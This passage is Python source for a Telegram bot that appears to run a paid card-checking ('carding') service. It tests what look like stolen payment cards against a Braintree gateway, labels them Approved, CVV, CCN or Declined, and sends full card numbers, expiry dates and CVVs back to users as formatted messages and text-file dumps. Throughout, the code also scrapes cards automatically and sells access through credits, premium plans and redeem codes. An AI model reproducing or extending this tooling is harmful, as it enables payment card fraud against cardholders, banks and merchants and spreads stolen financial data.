                        # Build message with FATHI AZZAM design
                        # Limit to 5 cards to avoid Telegram's 4096 character limit
                        max_display = 5
                        combined_msg = f"<b>╔═════════════════════════════════════════╗</b>\n"
                        combined_msg += f"<b>     {title} - {len(cards)} cards (Session #{session_id})</b>\n"
                        combined_msg += f"<b>╚═════════════════════════════════════════╝</b>\n\n"

                        for idx, card in enumerate(cards[:max_display], 1):
                            # Use full card number if available, otherwise use BIN + last 4
                            cvv_display = card.get('cvv') or 'XXX'
                            if card.get('card_full') and card['card_full']:
                                card_display = f"{card['card_full']}|{card.get('exp_month', 'XX')}|{card.get('exp_year', 'XX')}|{cvv_display}"
                            else:
                                card_display = f"{card['card_bin']}••••••{card['card_last4']}|{card.get('exp_month', 'XX')}|{card.get('exp_year', 'XX')}|{cvv_display}"

                            country = card.get('country', 'Unknown') or 'Unknown'
                            brand = (card.get('card_brand') or 'Unknown').upper()
                            card_type = (card.get('card_type') or 'Unknown').upper()
                            category_raw = card.get('card_category', '') or ''
                            category = category_raw.title() if category_raw else ''
                            bank = (card.get('bank') or 'Unknown').title()
                            status = card.get('status', 'Unknown')
                            message = card.get('message', 'No message')

                            # Country flags
                            country_flags = {
                                'united states': '🇺🇸', 'us': '🇺🇸',
                                'united kingdom': '🇬🇧', 'uk': '🇬🇧',
                                'canada': '🇨🇦', 'ca': '🇨🇦',
                                'australia': '🇦🇺', 'au': '🇦🇺',
                                'germany': '🇩🇪', 'de': '🇩🇪',
                                'france': '🇫🇷', 'fr': '🇫🇷',
                                'italy': '🇮🇹', 'it': '🇮🇹',
                                'spain': '🇪🇸', 'es': '🇪🇸',
                                'brazil': '🇧🇷', 'br': '🇧🇷',
                                'mexico': '🇲🇽', 'mx': '🇲🇽',
                                'india': '🇮🇳', 'in': '🇮🇳',
                                'china': '🇨🇳', 'cn': '🇨🇳',
                                'japan': '🇯🇵', 'jp': '🇯🇵',
                                'south korea': '🇰🇷', 'kr': '🇰🇷',
                                'russia': '🇷🇺', 'ru': '🇷🇺',
                                'saudi arabia': '🇸🇦', 'sa': '🇸🇦',
                                'united arab emirates': '🇦🇪', 'ae': '🇦🇪',
                                'egypt': '🇪🇬', 'eg': '🇪🇬',
                                'taiwan': '🇹🇼', 'tw': '🇹🇼',
                                'romania': '🇷🇴', 'ro': '🇷🇴',
                                'switzerland': '🇨🇭', 'ch': '🇨🇭',
                                'colombia': '🇨🇴', 'co': '🇨🇴'
                            }

                            country_lower = country.lower()
                            flag = country_flags.get(country_lower, '🌍')
                            country_display = f"{country.title()} {flag}"

                            # Bank info display
                            bank_info = f"{bank} — {brand} — {card_type}"
                            if category:
                                bank_info += f" — {category}"

                            # Status display - handle Success, Approved, CVV, CCN, PostalCode, Declined
                            status_upper = status.upper()
                            if status_upper == 'CVV':
                                status_display = 'CVV ✅'
                                response_display = 'Insufficient Funds ✅'
                            elif status_upper == 'CCN':
                                status_display = 'CCN ✅'
                                response_display = 'CVV Mismatch ✅'
                            elif status_upper in ['APPROVED', 'SUCCESS', 'LIVE']:
                                status_display = 'Approved ✅'
                                response_display = 'Charged 5$ Successfully!'
                            elif status_upper == 'POSTALCODE':
                                status_display = 'Postal Code ❌'
                                response_display = 'AVS Mismatch ❌'
                            else:
                                status_display = 'Declined ❌'
                                response_display = message

                            combined_msg += f"""<b>♛════════════════════════════════════════════════♛</b>
        <b>⚜️     F  A  T  H  I     A  Z  Z  A  M     ⚜️</b>
<b>♛════════════════════════════════════════════════♛</b>
<b>💳  CARD     ::</b> <code>{card_display}</code>
<b>🏦  BANK     ::</b> {bank_info}
<b>🌍  COUNTRY  ::</b> {country_display}
<b>⚙️  GATEWAY  ::</b> BRAINTREE AUTO-SCRAPE
<b>✅  STATUS   ::</b> {status_display}
<b>⚡️  RESPONSE ::</b> {response_display}
<b>♛════════════════════════════════════════════════♛</b>
        <b>👑   D E S I G N E D   &   P O W E R E D   B Y   👑</b>
                <b>✦  F  A  T  H  I     A  Z  Z  A  M  ✦</b>
<b>♛════════════════════════════════════════════════♛</b>

"""

                        if len(cards) > max_display:
                            combined_msg += f"\n<b>➕ And {len(cards) - max_display} more cards</b>"

                        # Add "View All" button if there are more cards
                        if len(cards) > max_display:
                            from telegram import InlineKeyboardButton, InlineKeyboardMarkup
                            keyboard = [[InlineKeyboardButton("📄 View All Cards",
                                                              callback_data=f"autoscrape_viewall_{session_id}_{category}")]]
                            reply_markup = InlineKeyboardMarkup(keyboard)
                            await query.message.reply_text(combined_msg, parse_mode='HTML', reply_markup=reply_markup)
                        else:
                            await query.message.reply_text(combined_msg, parse_mode='HTML')
                    else:
                        await query.message.reply_text("❌ No cards found in this category", parse_mode='Markdown')
                else:
                    await query.message.reply_text("❌ Invalid category", parse_mode='Markdown')

            except Exception as e:
                import traceback
                error_msg = str(e)
                print(f"❌ Error fetching auto-scrape cards: {error_msg}")
                print(f"❌ Traceback: {traceback.format_exc()}")

                # Show more helpful error message to user
                if "connection" in error_msg.lower() or "timeout" in error_msg.lower():
                    user_msg = "❌ Database connection issue. Retrying... Please click the button again in a few seconds."
                else:
                    user_msg = f"❌ Error fetching cards: {error_msg[:100]}\n\nPlease try again or contact admin."

                await query.message.reply_text(user_msg, parse_mode='Markdown')
            finally:
                # Always release connection back to pool
                if conn is not None:
                    try:
                        release_connection(conn)
                    except Exception as cleanup_error:
                        print(f"⚠️ Error releasing connection: {cleanup_error}")

    # Handle Auto-Scrape "View All" button
    if data.startswith("autoscrape_viewall_"):
        # Format: autoscrape_viewall_{session_id}_{category}
        parts = data.split("_")

        # DEBUG: Print raw data and parsed parts
        print(f"🔍 DEBUG View All - Raw callback_data: '{data}'")
        print(f"🔍 DEBUG View All - Split parts: {parts}")
        print(f"🔍 DEBUG View All - Parts length: {len(parts)}")

        if len(parts) >= 4:
            session_id = int(parts[2])
            category = parts[3]

            print(f"📄 Auto-Scrape View All: session_id={session_id}, category={category}")

            from database import get_connection, release_connection
            from psycopg2.extras import RealDictCursor
            import io

            conn = None
            try:
                conn = get_connection()
                cursor = conn.cursor(cursor_factory=RealDictCursor)

                # Map category to status - ONLY allow valid AutoScrape categories
                status_map = {
                    'approved': ['Success', 'Approved', 'LIVE'],
                    'cvv': ['CVV'],
                    'ccn': ['CCN'],
                    'declined': ['Failure', 'Declined', 'DEAD'],
                    'postal': ['PostalCode'],
                }

                # Get statuses from map
                statuses = status_map.get(category.lower(), [])

                # DEBUG: Print status mapping
                print(f"🔍 DEBUG View All - Category: '{category}'")
                print(f"🔍 DEBUG View All - Mapped statuses: {statuses}")

                # Reject invalid categories
                if not statuses:
                    error_msg = f"❌ **Invalid category**: '{category}'\n\n"
                    error_msg += "✅ **Valid categories:**\n"
                    error_msg += "• Approved\n"
                    error_msg += "• CVV\n"
                    error_msg += "• CCN\n"
                    error_msg += "• Declined\n"
                    error_msg += "• Postal\n\n"
                    error_msg += f"💡 **Note:** '{category}' appears to be a card type (like Personal, Platinum, Classic), "
                    error_msg += "not a check result. Please use one of the valid categories above."

                    await query.message.reply_text(error_msg, parse_mode='Markdown')

                    if conn is not None:
                        release_connection(conn)

                    return

                if statuses:
                    placeholders = ','.join(['%s'] * len(statuses))
                    query_sql = f"""
                        SELECT card_full, exp_month, exp_year, cvv, status, message, 
                               country, card_brand, card_type, bank, gateway, checked_at
                        FROM card_checks
                        WHERE gateway = 'braintree_autoscrape'
                        AND session_id = %s
                        AND UPPER(status) IN ({placeholders})
                        ORDER BY checked_at DESC
                    """
                    upper_statuses = [s.upper() for s in statuses]

                    # DEBUG: Print SQL query and parameters
                    print(f"🔍 DEBUG SQL - Query: {query_sql}")
                    print(f"🔍 DEBUG SQL - session_id: {session_id}")
                    print(f"🔍 DEBUG SQL - statuses: {upper_statuses}")

                    cursor.execute(query_sql, [session_id] + upper_statuses)

                    cards = cursor.fetchall()
                    print(f"🔍 DEBUG SQL - Found {len(cards)} cards")
                    cursor.close()
                    release_connection(conn)
                    conn = None

                    if cards:
                        # Create TXT file with all cards
                        category_names = {
                            'approved': 'Approved',
                            'cvv': 'CVV',
                            'ccn': 'CCN',
                            'declined': 'Declined',
                            'postal': 'PostalCode'
                        }

                        category_name = category_names.get(category.lower(), category.upper())

                        # Detect gateway type from first card
                        first_gateway = cards[0].get('gateway', 'unknown')
                        is_autoscrape = 'autoscrape' in first_gateway.lower()

                        # Build TXT content
                        txt_content = f"═══════════════════════════════════════\n"
                        if is_autoscrape:
                            txt_content += f"  AUTO-SCRAPE {category_name.upper()} CARDS\n"
                        else:
                            txt_content += f"  {category_name.upper()} CARDS\n"
                        txt_content += f"  Session #{session_id} - Total: {len(cards)}\n"
                        txt_content += f"═══════════════════════════════════════\n\n"

                        for idx, card in enumerate(cards, 1):
                            card_full = card.get('card_full') or 'XXXXXXXXXXXX'
                            exp_month = card.get('exp_month', 'XX')
                            exp_year = card.get('exp_year', 'XX')
                            cvv = card.get('cvv') or 'XXX'
                            status = card.get('status', 'Unknown')
                            message = card.get('message', 'No message')
                            country = card.get('country', 'Unknown')
                            brand = card.get('card_brand', 'Unknown')
                            card_type = card.get('card_type', 'Unknown')
                            bank = card.get('bank', 'Unknown')

                            txt_content += f"{idx}. {card_full}|{exp_month}|{exp_year}|{cvv}\n"
                            txt_content += f"   Status: {status}\n"
                            txt_content += f"   Response: {message}\n"
                            txt_content += f"   Bank: {bank}\n"
                            txt_content += f"   Info: {brand} - {card_type}\n"
                            txt_content += f"   Country: {country}\n"
                            txt_content += f"   ───────────────────────────────────\n\n"

                        # Send as file
                        file_buffer = io.BytesIO(txt_content.encode('utf-8'))
                        filename_prefix = "autoscrape" if is_autoscrape else "cards"
                        file_buffer.name = f"{filename_prefix}_{category}_session{session_id}.txt"

                        await query.message.reply_document(
                            document=file_buffer,
                            filename=f"{filename_prefix}_{category}_session{session_id}.txt",
                            caption=f"📄 All {category_name} cards from Session #{session_id}\n\n✅ Total: {len(cards)} cards"
                        )
                    else:
                        await query.message.reply_text("❌ No cards found", parse_mode='Markdown')
                else:
                    # More detailed error message
                    await query.message.reply_text(
                        f"❌ Invalid category: '{category}'\n\n"
                        f"Available: approved, cvv, ccn, declined, postal",
                        parse_mode='Markdown'
                    )

            except Exception as e:
                import traceback
                print(f"❌ Error generating View All file: {e}")
                print(f"❌ Traceback: {traceback.format_exc()}")
                await query.message.reply_text(f"❌ Error: {str(e)[:100]}", parse_mode='Markdown')
            finally:
                if conn is not None:
                    try:
                        release_connection(conn)
                    except Exception as cleanup_error:
                        print(f"⚠️ Error releasing connection: {cleanup_error}")
        else:
            # If parts length is not >= 4
            print(f"⚠️ Invalid callback format - expected >= 4 parts, got {len(parts)}")
            await query.message.reply_text("❌ Invalid button format. Please try again.", parse_mode='Markdown')


async def main():
    global AUTO_SCRAPE_MANAGER

    init_database()

    if ADMIN_ID > 0:
        init_admin_user(ADMIN_ID)
        print(f"✅ Admin user initialized: {ADMIN_ID}")

    print("=" * 60)
    print("🤖 Telegram Bot Starting...")
    print(f"Bot Token: {BOT_TOKEN[:20]}...")
    if ADMIN_ID > 0:
        print(f"Admin ID: {ADMIN_ID}")
    print("=" * 60)

    app = ApplicationBuilder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("check", check_command))
    app.add_handler(CommandHandler("stats", stats_command))
    app.add_handler(CommandHandler("credits", credits_command))
    app.add_handler(CommandHandler("turbo", turbo_command))
    app.add_handler(CommandHandler("recent", recent_command))
    app.add_handler(CommandHandler("myid", myid_command))
    app.add_handler(CommandHandler("myplan", myplan_command))
    app.add_handler(CommandHandler("queue", queue_command))
    app.add_handler(CommandHandler("stop", stop_command))
    app.add_handler(CommandHandler("remaining", remaining_command))

    app.add_handler(CommandHandler("adduser", adduser_command))
    app.add_handler(CommandHandler("removeuser", removeuser_command))
    app.add_handler(CommandHandler("users", users_command))
    app.add_handler(CommandHandler("makeadmin", makeadmin_command))
    app.add_handler(CommandHandler("premium", premium_command))
    app.add_handler(CommandHandler("free", free_command))
    app.add_handler(CommandHandler("subs", subs_command))
    app.add_handler(CommandHandler("addcredits", addcredits_command))
    app.add_handler(CommandHandler("stopbot", stopbot_command))
    app.add_handler(CommandHandler("startbot", startbot_command))
    app.add_handler(CommandHandler("createcode", createcode_command))
    app.add_handler(CommandHandler("codes", codes_command))
    app.add_handler(CommandHandler("scrape", scrape_command))
    app.add_handler(CommandHandler("autoscrape", autoscrape_command))
    app.add_handler(CommandHandler("autoscrape_debug", autoscrape_debug_command))

    app.add_handler(CommandHandler("redeem", redeem_command))
    app.add_handler(CommandHandler("online", online_command))
    app.add_handler(CommandHandler("buy", buy_command))

    app.add_handler(CallbackQueryHandler(button_callback))

    # Payment handlers
    from telegram.ext import PreCheckoutQueryHandler
    app.add_handler(PreCheckoutQueryHandler(precheckout_callback))
    app.add_handler(MessageHandler(filters.SUCCESSFUL_PAYMENT, successful_payment_callback))

    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))

    print("✅ Bot is running! Send cards to test them.")
    print("=" * 60)

    # Initialize AutoScrapeManager
    AUTO_SCRAPE_MANAGER = AutoScrapeManager(app)

    # Start AutoScrapeManager
    autoscrape_started = await AUTO_SCRAPE_MANAGER.start()
    if autoscrape_started:
        print("✅ AutoScrapeManager started successfully")
    else:
        print("⚠️  AutoScrapeManager not available (missing Telegram API credentials)")

    # Start queue worker
    loop = asyncio.get_event_loop()
    loop.create_task(queue_worker())

    # Run bot with graceful shutdown
    try:
        async with app:
            await app.start()
            await app.updater.start_polling()

            # Keep bot running
            await asyncio.Event().wait()
    except KeyboardInterrupt:
        print("\n🛑 Shutting down bot...")
    finally:
        # Graceful shutdown
        if AUTO_SCRAPE_MANAGER:
            print("🛑 Stopping AutoScrapeManager...")
            await AUTO_SCRAPE_MANAGER.stop()

        await app.stop()
        print("✅ Bot stopped gracefully")


if __name__ == '__main__':
    asyncio.run(main())
